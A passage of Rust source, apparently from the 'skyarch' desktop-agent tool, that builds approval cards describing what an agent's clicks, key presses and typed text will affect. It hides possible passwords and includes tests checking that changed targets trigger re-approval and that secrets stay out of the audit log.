}

/// Reads what `action` is done to now, and its control as it is now. `verdict` is the policy's,
/// if it has just judged the action; `strict` whether the card asks for a key press.
#[allow(clippy::too_many_arguments)]
fn read(
    held: &mut Taken<'_>,
    apps: &Apps,
    action: &Action,
    target: Option<&Control>,
    effect: Effect,
    verdict: Option<Verdict>,
    strict: bool,
) -> Result<(Card, Option<Control>), String> {
    let text = |e: crate::desktop::Error| e.to_string();
    // With a control, the pointer is only what is left when that can't be used.
    held.desktop
        .reaches(action, target.is_none())
        .map_err(text)?;
    let keys = matches!(action, Action::Type { .. } | Action::Key { .. });
    // First, as the window's title may change with it.
    let into = match held.desktop.aimed(action).map_err(text)?.first() {
        Some(window) if keys => aimed_at(held, apps, action, window),
        _ => Aimed::default(),
    };
    if into.showed
        && let Some(window) = held.desktop.aimed(action).map_err(text)?.first()
    {
        // From here on the person may have changed it: what stands there is what counts.
        held.desktop.typed_shows(window);
    }
    let (windows, fronts) = places(held, action)?;
    let control = match (target, held.agent.bus(), windows.first()) {
        (Some(control), Some(bus), Some(window)) => {
            let now = controls::again(bus, window, control)
                .ok_or_else(|| format!("{} is no longer on screen", control.describe()))?;
            Some(now)
        }
        _ => None,
    };
    let verdict = verdict.unwrap_or_else(|| {
        // Judged where the control is now.
        let action = match (action, &control) {
            (Action::Activate { control: name, .. }, Some(now)) => Action::Activate {
                control: name.clone(),
                at: now.center(),
            },
            _ => action.clone(),
        };
        held.agent
            .judge(&held.desktop, apps, &action, control.as_ref())
            .declared(effect)
    });
    if !keys && let Some(typed) = windows.first().and_then(|w| held.desktop.typed_in(w)) {
        // What was typed before a click on Send is part of what is sent.
        stops::pause(PRESSED.saturating_sub(typed.at.elapsed()));
    }
    // In a password field the text is for that alone.
    let running = held.agent.running().clone();
    let has_password = keys && !verdict.secret && {
        let line = into.terminal.as_ref().map(|t| t.line.as_str());
        let into = line.or(into.field.as_deref()).unwrap_or_default();
        let has = |secrets: &Secrets| has_secret(&secrets.certain(), action, into);
        running.by_secrets(held.desktop.serving(), has)
    };
    let blind = has_password.then(|| Different::new(HIDDEN, UNSHOWABLE.into()));
    let mut card = Card {
        strict,
        blind,
        size: into.size,
        logged: verdict.logged.clone(),
        refused: verdict.tier == Tier::Refuse,
        ends: verdict.ends.clone(),
        asking: Some(asking(
            &held.desktop,
            apps,
            action,
            &verdict,
            windows.first(),
            into.told,
        )),
        windows: Seen::all(&windows),
        fronts,
        ..Card::default()
    };
    match held.desktop.starts(action) {
        Ok(starts) => {
            if let (Some(entry), Some(asking)) = (&starts, &mut card.asking) {
                entry.shown_on(asking);
                if let Action::Open { .. } = action {
                    let app = format!("With the app “{}”", entry.name);
                    asking.facts.insert(0, fact("program", false, app));
                }
            }
            card.starts = starts;
        }
        Err(why) => card.blind = Some(Different::new("its entry has just changed", why)),
    }
    // Each place by what is there, and by a picture where that can't be told.
    let mut unknown: Vec<(Option<&Window>, Option<Point>)> = Vec::new();
    let hyprland = held.desktop.hyprland().clone();
    let mut trees = Trees {
        hyprland: &hyprland,
        read: HashMap::new(),
    };
    let bus = held.agent.bus();
    if let Some(control) = &control {
        card.control = Some((control.node.clone(), told_control(control)));
        // Of a click in a long text, what is by the place clicked.
        let at = match action {
            Action::Click { at: Some(at), .. } => *at,
            _ => control.center(),
        };
        let window = windows.first();
        if !card.look(trees.of(bus, window), at, false) {
            unknown.push((window, Some(at)));
        }
    } else if keys {
        let window = windows.first();
        if into.terminal.is_some() {
            card.terminal = into.terminal;
        } else if let (Some(window), Some((node, info))) = (window, &into.focus) {
            card.control = Some((node.clone(), told_focus(info)));
            card.field = into.field;
            let seen = info.extents.is_some_and(|e| {
                let at = Point {
                    x: window.at[0] + e.x + e.width / 2,
                    y: window.at[1] + e.y + e.height / 2,
                };
                // Keys in a list or a page go to what is selected in it.
                let holds = e.height > controls::TALLEST && card.field.is_none();
                let read = card.look(trees.of(bus, Some(window)), at, holds);
                let selected = card.content.iter().any(|c| !c.selected.is_empty());
                read && (!holds || selected)
            });
            if !seen || into.unread {
                unknown.push((Some(window), None));
            }
        } else if window.is_some() {
            unknown.push((window, None));
        }
    } else {
        let fronts = card.fronts.clone();
        let mut places: Vec<(Point, Option<&Window>)> = pointed(action)
            .into_iter()
            .zip(&fronts)
            .map(|(at, front)| (at, window_of(&windows, front)))
            .collect();
        // Without the accessibility tree, a click on the control's place.
        if let Action::Activate { at, .. } = action {
            places.push((*at, windows.first()));
        }
        for (at, window) in places {
            let tree = trees.of(bus, window);
            let found = tree
                .as_ref()
                .and_then(|(_, window, c)| Some((*window, control_at(&c.list, at, 0)?)));
            let known = found.is_some_and(|(window, control)| {
                // Of a drag's two, the names are enough: `by` holds both.
                card.by.push(told_control(control));
                card.under.push((at, window.clone(), control.clone()));
                card.look(tree, at, false)
            });
            if !known {
                // A layer's too: what is under it is another window's.
                unknown.push((window, Some(at)));
            }
        }
    }
    for (window, at) in unknown {
        let picture = held
            .desktop
            // With a key press, all of the window is what it may act on.
            .picture(window, at.filter(|_| !strict || window.is_none()));
        // Without a picture, what can be read must do: the control, or for keys that go to an
        // unknown one what the window holds. Of a place without a control nothing can.
        if let Err(e) = &picture {
            let bus = held.agent.bus();
            if card.control.is_none() && (at.is_some() || !card.hold(trees.of(bus, window))) {
                card.blind = Some(Different::new(
                    BLIND,
                    format!(
                        "the place can't be looked at ({e}), and nothing there can be read either"
                    ),
                ));
            }
        }
        card.pictures.push(picture.ok());
    }
    if let Some(asking) = &mut card.asking
        && running.by_secrets(asking.request, |secrets| {
            let secrets = secrets.certain();
            [&asking.action, &asking.target, &asking.detail]
                .into_iter()
                .any(|text| secrets.are_in(text))
        })
    {
        asking.why = format!("{}; {LEFT_OUT}", asking.why);
    }
    if card.pictures.iter().any(Option::is_none)
        && let Some(asking) = &mut card.asking
    {
        asking.why = format!("{}; {UNSEEN}", asking.why);
    }
    Ok((card, control))
}

/// Whether what `action` types, or runs or sends of what stands there (a command line, a field's text),
/// has one of the `secrets` in it. A card would hide that part, and what the person approves has to be
/// on it.
fn has_secret(secrets: &Secrets, action: &Action, there: &str) -> bool {
    let typed = matches!(action, Action::Type { text } if secrets.are_in(text));
    typed || secrets.spelt_by(action) || secrets.are_in(there)
}

/// What a key or typed text goes into, once it has settled.
#[derive(Default)]
struct Aimed {
    /// As the card shows it; empty when there is nothing to show.
    told: String,
    /// What the terminal shows of what a key does.
    terminal: Option<Screen>,
    /// The control with keyboard focus, and its text if it is a field that isn't a password's.
    focus: Option<(Node, Info)>,
    field: Option<String>,
    /// It is such a field, and its text couldn't be read.
    unread: bool,
    /// How long the command line or that text is.
    size: Option<Size>,
    /// All that the agent typed there last shows.
    showed: bool,
}

fn aimed_at(held: &Taken<'_>, apps: &Apps, action: &Action, window: &Window) -> Aimed {
    let last = held.desktop.typed_in(window);
    if let Some(last) = last.filter(|t| t.text.is_none()) {
        stops::pause(PRESSED.saturating_sub(last.at.elapsed()));
    }
    let key = matches!(action, Action::Key { .. });
    let kitty = Kitty::for_window(window);
    if is_terminal(apps, window) {
        // At a password prompt what was typed never shows.
        let hidden = kitty.as_ref().is_some_and(|k| k.asks() != Asks::No);
        let typed = last.and_then(|t| t.text.as_deref()).filter(|_| !hidden);
        let ours = held.desktop.line_now(window);
        let shows = |now: &Prompt| hidden || shows_typed(&now.line, typed, &ours);
        let mut unread = None;
        let (prompt, doubt) = match kitty {
            Some(kitty) => settled::settled(
                settled::PACE,
                || kitty.prompt().map_err(|why| unread = Some(why)).ok(),
                |a, b| a.line == b.line,
                // A program takes what is typed as it likes: only the last text is waited for there.
                |now| match &now.terminal.program {
                    Some(_) => typed.is_none_or(|typed| {
                        settled::holds_typed(&now.line.text, now.line.before.as_deref(), typed)
                    }),
                    None => shows(now),
                },
            ),
            None => (None, Some(Doubt::Unread)),
        };
        let missing = prompt.as_ref().is_some_and(|now| !shows(now));
        let doubt = doubt.or(missing.then_some(Doubt::Typed));
        let cut = prompt.as_ref().filter(|_| !hidden);
        let cut = cut.and_then(|now| cut_off(now, &ours));
        // What was typed may be missing for just that.
        let doubt = doubt.filter(|d| *d != Doubt::Typed).or(cut).or(doubt);
        // The last text may show, but not what was typed before it.
        let all = doubt.is_none()
            && prompt.as_ref().is_some_and(|now| {
                let line = &now.line;
                hidden || !line.above && ours.all_shows_on(&line.text, line.before.as_deref())
            });
        // What went into a password field, or may have, isn't told.
        let running = held.agent.running();
        let secret = running.by_secrets(held.desktop.serving(), |s| ours.has(s));
        let note = match hidden {
            true => Some(HIDES.to_owned()),
            false => typed_there(&ours, secret, prompt.as_ref(), all),
        };
        let line = prompt.as_ref().map(|p| &p.line);
        let whole = doubt.is_none() && line.is_some_and(|l| !l.above);
        let whole = whole && all;
        return Aimed {
            size: Some(Size::of(line.map_or("", |l| &l.text), whole)),
            showed: !hidden && all && (typed.is_some() || ours.typed().is_some()),
            told: [
                Some(command_told(
                    action,
                    prompt.as_ref().ok_or(unread.as_deref()),
                    doubt,
                )),
                note,
            ]
            .into_iter()
            .flatten()
            .collect::<Vec<_>>()
            .join("\n"),
            terminal: prompt.as_ref().map(Screen::of),
            ..Aimed::default()
        };
    }
    let Some((node, info)) = held.agent.aimed_in(&held.desktop, window) else {
        return Aimed::default();
    };
    let typed = last.as_ref().and_then(|t| t.shows_in(&node));
    if typed.is_none()
        && let Some(last) = last.as_ref().filter(|t| t.text.is_some())
    {
        // It went into another field, which may have changed this one.
        stops::pause(PRESSED.saturating_sub(last.at.elapsed()));
    }
    // A password's text is read by nobody.
    let field = info.states.has(States::EDITABLE) && info.role != PASSWORD;
    let mut aimed = Aimed::default();
    if let Some(bus) = held.agent.bus().filter(|_| field) {
        let (text, doubt) = settled::settled(
            settled::PACE,
            || bus.text(&node).ok(),
            |a, b| a == b,
            |now: &String| typed.is_none_or(|typed| now.contains(typed)),
        );
        let typing = matches!(action, Action::Type { .. });
        let replaces = typing && held.agent.replaces(&held.desktop, window, &info);
        // A document isn't told, but for a field that already holds a part of the text.
        let adds = typing && !replaces && controls::one_line(&info);
        if (replaces || adds) && text.as_ref().is_none_or(|t| !t.is_empty()) {
            aimed.told = format!(
                "{}:\n{}",
                if replaces {
                    "It takes the place of what is in the field"
                } else {
                    "It is added to what is in the field"
                },
                settled::told(
                    "The field's text",
                    text.as_deref().unwrap_or_default(),
                    doubt
                )
            );
        }
        if key {
            aimed.told = match (&text, doubt) {
                (Some(text), None) if text.trim().is_empty() => "The field is empty.".into(),
                (Some(text), None) => format!("In the field:\n{}", settled::shown(text)),
                (text, _) => settled::told(
                    "The field's text",
                    text.as_deref().unwrap_or_default(),
                    doubt,
                ),
            };
        }
        aimed.unread = text.is_none();
        aimed.showed = typed.is_some() && doubt.is_none();
        aimed.size = Some(Size::of(
            text.as_deref().unwrap_or_default(),
            text.is_some() && doubt.is_none(),
        ));
        aimed.field = text;
    }
    if !field && matches!(action, Action::Type { .. }) && controls::one_line(&info) {
        aimed.told = if held.agent.replaces(&held.desktop, window, &info) {
            "It takes the place of what is in the field, which isn't shown.".into()
        } else {
            "It is added to what is in the field, which isn't shown.".into()
        };
    }
    aimed.focus = Some((node, info));
    aimed
}

/// Said where a password prompt, or what may be one, takes the keys.
const HIDES: &str = "What is typed there may be a password: it isn't shown.";

/// Whether it needs no more waiting for what skyarch typed to show on `line`: `ours`, of which the last was
/// the text `last`. That one alone is enough where it is no single character, as it comes last: what is
/// missing before it won't come either, and is told ([`typed_there`]).
fn shows_typed(line: &CommandLine, last: Option<&str>, ours: &Line) -> bool {
    let before = line.before.as_deref();
    let last = last.filter(|last| last.trim().chars().nth(1).is_some());
    last.is_some_and(|last| settled::holds_typed(&line.text, before, last))
        || ours.shows_on(&line.text, before)
}

/// Whether the line of a shell may be drawn from its middle on, as bash does with
/// `horizontal-scroll-mode`: then it begins with `<`. A command may as well where the prompt is empty, or on a
/// line of its own, but only one that skyarch typed as a whole is known to; and so may a prompt.
fn begins_cut(prompt: &Prompt, ours: &Line) -> bool {
    let line = &prompt.line;
    // The text may begin on a line above the cursor's.
    let begins = |text: &str| text.starts_with('<');
    prompt.terminal.program.is_none()
        && (begins(&line.text) || line.before.as_deref().is_some_and(begins))
        && !ours.is_all_of(&line.text)
}

/// What the shell may have left out of its line, if anything.
fn cut_off(prompt: &Prompt, ours: &Line) -> Option<Doubt> {
    match (begins_cut(prompt, ours), prompt.line.cut) {
        (true, true) => Some(Doubt::CutAround),
        (true, false) => Some(Doubt::CutBefore),
        (false, true) => Some(Doubt::CutAfter),
        (false, false) => None,
    }
}

/// What skyarch typed on a command line, unless `all` of it shows there: in a shell that shows nothing of
/// what is typed, that is all there is to go by. `secret` says that it may have a password in it.
fn typed_there(ours: &Line, secret: bool, prompt: Option<&Prompt>, all: bool) -> Option<String> {
    if all {
        return None;
    }
    // What a key does there is that program's own affair.
    let program = prompt.is_some_and(|p| p.terminal.program.is_some());
    let earlier = ours.earlier().then_some(match program {
        true => "skyarch typed something there for an earlier request, which may still be there.",
        false => {
            "skyarch typed something there for an earlier request. It may still be on the line, \
             and Enter would run it too."
        }
    });
    let typed = ours.typed().map(|typed| match secret {
        true => "skyarch typed a text there that may be a password: it isn't shown.".into(),
        false => told_typed(typed, program),
    });
    let notes: Vec<String> = earlier
        .map(str::to_owned)
        .into_iter()
        .chain(typed)
        .collect();
    (!notes.is_empty()).then(|| notes.join("\n"))
}

/// `typed` as the card says it, with a `program` in front or the shell.
fn told_typed(typed: Typed, program: bool) -> String {
    let (said, typed) = match (typed, program) {
        (Typed::Line(line), false) => ("skyarch typed this, and Enter may run it", line),
        (Typed::Line(line), true) => (
            "skyarch typed this, and the program decides what Enter does with it",
            line,
        ),
        (Typed::Keys(keys), false) => (
            "skyarch pressed these keys. The terminal may have changed them, so what Enter runs may \
             differ",
            keys,
        ),
        (Typed::Keys(keys), true) => (
            "skyarch pressed these keys, and the program decides what they and Enter do",
            keys,
        ),
    };
    format!("{said}:\n{}", settled::shown(&typed))
}

/// The command line that `action`'s key would run, or its text goes into, as the card shows it;
/// without a `prompt`, why there is none, if that is known.
fn command_told(
    action: &Action,
    prompt: Result<&Prompt, Option<&str>>,
    doubt: Option<Doubt>,
) -> String {
    let unread = prompt.err().flatten();
    let prompt = prompt.ok();
    let line = prompt.map(|p| p.line.text.as_str()).unwrap_or_default();
    let above = prompt.is_some_and(|p| p.line.above);
    let doubt = doubt.or(above.then_some(Doubt::Above));
    let mut told = match (prompt, doubt) {
        // A program that hides its cursor, or asks above it, or a shell that doesn't show what is typed.
        (Some(prompt), None | Some(Doubt::Typed)) if line.trim().is_empty() => format!(
            "The terminal shows no text where {} would go. The terminal ends:\n{}",
            match action {
                Action::Type { .. } => "this text",
                Action::Key { combos } if combos.iter().any(|key| enters(key)) => "Enter",
                _ => "the key",
            },
            ending(&prompt.terminal.screen)
        ),
        (_, None) if matches!(action, Action::Type { .. }) => {
            format!("Typed into this line:\n{}", settled::shown(line))
        }
        _ => settled::told("The command line", line, doubt),
    };
    if let Some(why) = unread {
        told += &format!("\n({why})");
    }
    if let Some(program) = prompt.and_then(|p| p.terminal.program.as_ref()) {
        told.insert_str(
            0,
            &format!("{program} runs there, which decides what this does.\n"),
        );
    }
    if matches!(action, Action::Key { combos } if combos.len() > 1) {
        told.insert_str(
            0,
            "Several keys are pressed: another line than this may run.\n",
        );
    }
    told
}

/// Whether the key named so is Enter, or does the same.
fn enters(key: &str) -> bool {
    key.parse().is_ok_and(left::enters)
}

/// The one of `windows` that is in `front`; `None` for a layer.
fn window_of<'a>(windows: &'a [Window], front: &Front) -> Option<&'a Window> {
    windows.iter().find(|w| *front == Front::Window(w.address))
}

/// A control as a card names it: with whether it can be used, and whether it is on, as using it
/// again would turn it off.
fn told_control(control: &Control) -> String {
    let mut told = control.describe();
    if control.disabled {
        told += " (disabled)";
    }
    for state in &control.on {
        told += &format!(" ({state})");
    }
    told
}

/// The control the keys go to, as a card compares it.
fn told_focus(info: &Info) -> String {
    format!("{} {}", info.role, info.name)
}

/// The last lines of a terminal's screen that aren't blank.
fn ending(screen: &str) -> String {
    let lines: Vec<&str> = screen.lines().filter(|l| !l.trim().is_empty()).collect();
    lines[lines.len().saturating_sub(TERMINAL_LINES)..].join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::kitty::Reader;
    use std::thread;

    fn card() -> Card {
        Card {
            asking: Some(Asking {
                tier: 2,
                action: "Click".into(),
                target: "button \"Delete\" in org.gnome.Nautilus".into(),
                away: String::new(),
                why: "deleting, buying or paying".into(),
                request: Some(1),
                ..Asking::default()
            }),
            windows: vec![Seen {
                address: Address(1),
                pid: 100,
                class: "org.gnome.Nautilus".into(),
                title: "Documents".into(),
            }],
            control: Some((
                Node::new(":1.5", "/org/a11y/1").unwrap(),
                "button \"Delete\"".into(),
            )),
            by: vec!["notes.txt".into(), "12 kB".into()],
            field: Some("hi".into()),
            ..Card::default()
        }
    }

    /// What is told of a card that became `change`d while it waited.
    fn after(change: impl FnOnce(&mut Card)) -> Option<String> {
        let mut now = card();
        change(&mut now);
        card().difference(&now).map(|d| d.told)
    }

    #[test]
    fn the_same_target_is_still_covered() {
        assert_eq!(after(|_| {}), None);
        // A count in the title is no other window.
        assert_eq!(after(|c| c.windows[0].title = "(3) Documents".into()), None);
    }

    #[test]
    fn a_terminal_may_be_closed_while_its_build_goes_on_or_is_done() {
        let kitty = |ends: Ends, title: &str| {
            let mut card = card();
            card.strict = true;
            card.windows[0].class = "kitty".into();
            card.windows[0].title = title.into();
            card.control = None;
            card.field = None;
            let asking = card.asking.as_mut().unwrap();
            asking.tier = if ends.nothing() { 0 } else { 2 };
            asking.action = format!("Close the window “{title}” of kitty");
            asking.target = format!("kitty, where {}", ends.told());
            card.ends = Some(ends);
            card
        };
        let build = kitty(Ends::test(&[(40, "make")], false), "make");
        assert_eq!(build.difference(&build), None);
        assert_eq!(build.difference(&kitty(Ends::default(), "~/src")), None);
        let other = kitty(Ends::test(&[(41, "vim")], false), "vim notes");
        let why = build.difference(&other).unwrap().told;
        assert_eq!(why, "now vim is running there, and before make is running");
        // In another window it isn't agreed to, whatever runs there.
        let mut elsewhere = kitty(Ends::default(), "make");
        elsewhere.windows[0].address = Address(2);
        assert!(build.difference(&elsewhere).is_some());
        // What the model says it causes still counts.
        let mut more = kitty(Ends::test(&[(40, "make")], false), "make");
        let mut less = more.clone();
        less.asking.as_mut().unwrap().tier = 1;
        more.asking.as_mut().unwrap().tier = 2;
        assert!(less.difference(&more).is_some());
    }

    #[test]
    fn a_field_that_became_unknown_or_a_password_is_asked_about_again() {
        use crate::policy::{Facts, Field, Policy};
        let typing = |role: Option<&str>, field| {
            let verdict = Policy::floor()
                .judge(&[Facts {
                    action: "type",
                    class: Some("firefox".into()),
                    target: match role {
                        Some(role) => format!("{role} \"Name\" in firefox"),
                        None => "an unknown field in firefox".into(),
                    },
                    role: role.map(Into::into),
                    typed: Some("hunter2".into()),
                    field,
                    ..Facts::default()
                }])
                // As the model says what it does, so that a known field needs approval as well.
                .declared(Effect::Send);
            let mut card = card();
            let asking = card.asking.as_mut().unwrap();
            asking.tier = if verdict.tier == Tier::Physical { 2 } else { 1 };
            asking.why = verdict.reason();
            asking.target = verdict.target;
            card.control = role.map(|role| {
                let node = Node::new(":1.5", "/org/a11y/1").unwrap();
                (node, format!("{role} Name"))
            });
            card.field = None;
            card
        };
        let known = typing(Some("entry"), Field::Known);
        let password = typing(Some(PASSWORD), Field::Known);
        let untold = typing(None, Field::Untold);
        let maybe = typing(None, Field::MaybePassword);
        for same in [&known, &password, &untold, &maybe] {
            assert_eq!(same.difference(same), None);
        }
        for (was, now) in [
            (&known, &password),
            (&known, &untold),
            (&known, &maybe),
            (&untold, &maybe),
            (&untold, &password),
            (&maybe, &password),
        ] {
            let why = was.difference(now);
            assert!(why.is_some(), "{:?} to {:?}", was.asking, now.asking);
        }
        let why = untold.difference(&maybe).unwrap().told;
        assert!(why.contains("it may be a password field"), "{why}");
    }

    #[test]
    fn a_field_that_is_lost_after_the_answer_is_told_as_that() {
        // Not known to be the password field any more, its text would be shown.
        let why = after(|c| {
            c.control = None;
            c.blind = Some(Different::new(HIDDEN, UNSHOWABLE.into()));
        });
        let why = why.unwrap();
        assert!(why.starts_with("it can't be told any more what"), "{why}");
        let why = after(|c| c.blind = Some(Different::new(HIDDEN, UNSHOWABLE.into())));
        assert_eq!(why.unwrap(), UNSHOWABLE);
    }

    #[test]
    fn each_look_after_an_answer_reads_the_focus_anew() {
        use std::cell::Cell;
        // Whether the reading still counts, and the looks taken.
        let on = || (Cell::new(true), 0);
        let looked = |on: &mut (Cell<bool>, i32), fits_at: i32| {
            look_twice(
                on,
                |on| on.0.set(false),
                |on| {
                    assert!(!on.0.replace(true), "judged on the reading before");
                    on.1 += 1;
                    (on.1 >= fits_at).then_some(on.1).ok_or("other".into())
                },
                || Ok(()),
            )
        };
        assert_eq!(looked(&mut on(), 1), Ok(1));
        assert_eq!(looked(&mut on(), 2), Ok(2));
        assert_eq!(looked(&mut on(), 3), Err("other".into()));
        // Stopped meanwhile: no second look.
        let mut looks = 0;
        let stopped = look_twice(
            &mut looks,
            |_| {},
            |looks| {
                *looks += 1;
                Err::<(), _>("other".into())
            },
            || Err("stopped".into()),
        );
        assert_eq!((stopped, looks), (Err("stopped".into()), 1));
    }

    #[test]
    fn what_comes_while_the_answer_settles_is_seen() {
        use std::cell::Cell;
        let at = Point { x: 1, y: 1 };
        let actions = [
            // Through the tree, or with the pointer.
            Action::Click {
                at: Some(at),
                button: skyarch_tools::MouseButton::Left,
                double: false,
            },
            Action::Activate {
                control: "button \"Send\"".into(),
                at,
            },
            Action::Type { text: "a".into() },
            Action::Key {
                combos: vec!["enter".into()],
            },
        ];
        assert!(actions.iter().all(uses_focus));
        assert!(!uses_focus(&Action::Revert));
        let over = |stopped: &Cell<bool>| Stopped::over(stopped.get(), false, false);
        // The person stops it while it is waited for: it isn't even looked at.
        let (stopped, mut looks) = (Cell::new(false), 0);
        let look = |looks: &mut i32| {
            *looks += 1;
            Ok(*looks)
        };
        let done = look_after(
            &mut looks,
            || stopped.set(true),
            || over(&stopped),
            |_| {},
            look,
        );
        assert_eq!(done.unwrap_err(), Stopped::by_person());
        assert_eq!(looks, 0);
        // Or while it is looked at.
        let stopped = Cell::new(false);
        let done = look_after(
            &mut (),
            || {},
            || over(&stopped),
            |()| {},
            |()| {
                stopped.set(true);
                Ok(())
            },
        );
        assert_eq!(done.unwrap_err(), Stopped::by_person());
        // The focus moves while it is waited for: that isn't what was approved.
        let focus = Cell::new("name");
        let look = |(): &mut ()| match focus.get() {
            "name" => Ok(()),
            _ => Err(Different::from("another control has the keyboard")),
        };
        let done = look_after(&mut (), || focus.set("title"), || Ok(()), |()| {}, look);
        assert_eq!(
            done.unwrap().unwrap_err().logged,
            "another control has the keyboard"
        );
        focus.set("name");
        assert!(
            look_after(&mut (), || {}, || Ok(()), |()| {}, look)
                .unwrap()
                .is_ok()
        );
    }

    #[test]
    fn another_window_or_title_is_not_covered() {
        let why = after(|c| {
            c.windows[0].address = Address(2);
            c.windows[0].class = "firefox".into();
        });
        assert_eq!(
            why.unwrap(),
            "the window there is another one now (firefox, it was org.gnome.Nautilus)"
        );
        let why = after(|c| c.windows[0].title = "Trash".into()).unwrap();
        assert_eq!(
            why,
            "the title of org.gnome.Nautilus is now “Trash”, it was “Documents”"
        );
        assert!(after(|c| c.windows.clear()).unwrap().contains("none"));
        // A numbered file: where a key press is needed, no number is a count of messages.
        for (strict, covered) in [(false, true), (true, false)] {
            let mut was = card();
            was.strict = strict;
            was.windows[0].title = "invoice (1) - Viewer".into();
            let mut now = was.clone();
            now.windows[0].title = "invoice (2) - Viewer".into();
            assert_eq!(was.difference(&now).is_none(), covered);
        }
        // Another program's window at the address of one that closed.
        assert!(after(|c| c.windows[0].pid = 200).is_some());
        assert_eq!(
            after(|c| c.fronts = vec![Front::Nothing]).unwrap(),
            "something else is in front there now"
        );
    }

    #[test]
    fn what_a_window_holds_is_compared() {
        let mut was = card();
        was.content = vec![Content {
            fields: vec!["anna@example.org".into(), "See you at 5".into()],
            amounts: vec!["€9.99".into()],
            selected: vec!["list item taxes.pdf".into()],
        }];
        let after = |change: fn(&mut Card)| {
            let mut now = was.clone();
            change(&mut now);
            was.difference(&now).map(|d| d.told)
        };
        assert_eq!(after(|_| {}), None);
        // A mail's recipient, wherever its field is; not told, as it is what somebody typed.
        let why = after(|c| c.content[0].fields[0] = "bob@example.org".into()).unwrap();
        assert!(
            why.contains("field") && !why.contains("example.org"),
            "{why}"
        );
        let why = after(|c| c.content[0].amounts[0] = "€99.90".into()).unwrap();
        assert!(why.contains("“€99.90” is there now, it was “€9.99”"));
        assert!(after(|c| c.content[0].selected.clear()).is_some());
        // It couldn't be read this time, or a picture had to do.
        assert!(after(|c| c.content.clear()).is_some());
    }

    #[test]
    fn a_press_that_got_no_answer_is_told_on_the_next_card() {
        let mut asked = Asked::default();
        let click = |node: &str| Deed::click(1, Some(node), Point { x: 9, y: 9 });
        let asking = card().asking.unwrap();
        let pay = click("/org/a11y/1");
        let did = |asked: &mut Asked, outcome: Result<(), Stopped>| {
            asked.does(&pay);
            asked.did(&outcome);
        };
        // Not done at all: nothing to say of it.
        did(&mut asked, Err("the control is disabled".into()));
        assert_eq!(asked.again(&asking, &pay), "");
        did(
            &mut asked,
            Err(Stopped::changed(UNANSWERED, "no answer".into())),
        );
        assert!(asked.again(&asking, &pay).contains("may have worked"));
        // The page was built anew: the same place counts too.
        let rebuilt = click("/org/a11y/7");
        assert!(asked.again(&asking, &rebuilt).contains("may have worked"));
        asked.changed = Some((asking.action.clone(), "its title changed".into()));
        assert!(
            asked
                .again(&asking, &pay)
                .starts_with("its title changed; ")
        );
        did(&mut asked, Ok(()));
        assert_eq!(asked.again(&asking, &pay), "");
    }

    #[test]
    fn a_window_that_cant_be_captured_is_told_by_what_can_be_read() {
        let content = |field: &str| Content {
            fields: vec![field.into()],
            ..Content::default()
        };
        // Keys to a control that isn't known, in a window that can't be captured.
        let unseen = |field: &str| Card {
            control: None,
            field: None,
            content: vec![content(field)],
            pictures: vec![None],
            ..card()
        };
        assert_eq!(unseen("ada").difference(&unseen("ada")), None);
        let why = unseen("ada").difference(&unseen("bob")).unwrap();
        assert!(why.told.contains("field"), "{}", why.told);
        // Then nothing there can be read any more either.
        let blind = Card {
            blind: Some(Different::new(BLIND, "the place can't be looked at".into())),
            ..unseen("ada")
        };
        let why = unseen("ada").difference(&blind).unwrap();
        assert_eq!(why.told, "the place can't be looked at");
    }

    #[test]
    fn a_picture_may_change_by_its_text_cursor_only() {
        let rect = |width, height| Rect {
            x: 5,
            y: 5,
            width,
            height,
        };
        assert!(is_caret(rect(2, 18), true) && is_caret(rect(2, 18), false));
        assert!(!is_caret(rect(20, 18), false));
        // The stroke that makes a minus a plus.
        assert!(is_caret(rect(2, 9), false) && !is_caret(rect(2, 9), true));
        assert!(!is_caret(rect(18, 2), true));
    }

    #[test]
    fn typed_text_is_not_told_of_an_action_that_was_declined() {
        let mut asking = card().asking.unwrap();
        assert_eq!(
            said(
                &Action::Focus {
                    window: "0x1".into()
                },
                &asking,
                false
            ),
            "Click on button \"Delete\" in org.gnome.Nautilus"
        );
        asking.action = "Type “hunter2”".into();
        let typing = Action::Type {
            text: "hunter2".into(),
        };
        assert!(said(&typing, &asking, false).starts_with("Type 7 characters on"));
    }

    #[test]
    fn a_secret_is_nowhere_in_the_log() {
        use crate::approvals::{Answer, Ended};
        use crate::audit::{Audit, Peer};
        use skyarch_tools::control::Call;
        const SECRET: &str = "hunter2";
        let dir = std::env::temp_dir().join(format!("skyarch-audit-{}", std::process::id()));
        let mut audit = Audit::open_in(&dir).unwrap();
        let peer = Peer { pid: 1, exe: None };
        let mut acted = |action: Action, was: &Card, now: &Card| {
            let call = Call::Act {
                action: action.clone(),
            };
            let id = audit.begin("agent", &peer, &call, None).unwrap();
            let mut asking = was.asking.clone().unwrap();
            asking.again = was.difference(now).map(|d| d.told).unwrap_or_default();
            for approved in [true, false] {
                let ended = Ended {
                    id: 7,
                    outcome: Outcome::Answered(Answer {
                        approved,
                        via: "key".into(),
                        for_request: false,
                        peer: peer.clone(),
                    }),
                    waited: Duration::ZERO,
                };
                let record = ended.record(asking.record(action.name(), &was.logged, was.size));
                audit.note(&id, "approval", record).unwrap();
            }
            let gone = Outcome::Gone(format!("kitty (“{SECRET}”) closed"));
            let gone = gone.approved(&said(&action, &asking, false)).unwrap_err();
            audit.end(&id, Err(gone), Duration::ZERO).unwrap();
            let why = was.difference(now).expect("it changed");
            assert!(!why.logged.contains(SECRET));
            let failed: Stopped = format!("the typed text {SECRET} is not there").into();
            for stopped in [Stopped::changed(why.logged, why.told), failed] {
                audit.end(&id, Err(stopped), Duration::ZERO).unwrap();
            }
        };
        let with = |change: &dyn Fn(&mut Card, &str)| {
            let mut both = [card(), card()];
            change(&mut both[0], SECRET);
            change(&mut both[1], "something else");
            both
        };
        let enter = Action::Key {
            combos: vec!["enter".into()],
        };
        let typed = Action::Type {
            text: SECRET.into(),
        };
        // A command with a secret, in a terminal whose title is the command.
        let [was, now] = with(&|c, text| {
            let line = format!("$ TOKEN={text} make");
            c.asking.as_mut().unwrap().detail.clone_from(&line);
            c.size = Some(Size::of(&line, true));
            c.field = None;
        });
        acted(enter.clone(), &was, &now);
        let [was, now] = with(&|c, text| c.windows[0].title = format!("TOKEN={text} make"));
        acted(enter.clone(), &was, &now);
        // Typed into a field, and what a field holds, also as its application names it.
        let [was, now] = with(&|c, text| {
            c.asking.as_mut().unwrap().action = format!("Type “{text}”");
            c.asking.as_mut().unwrap().detail = format!("In the field:\n{text}");
            c.field = Some(text.into());
        });
        acted(typed, &was, &now);
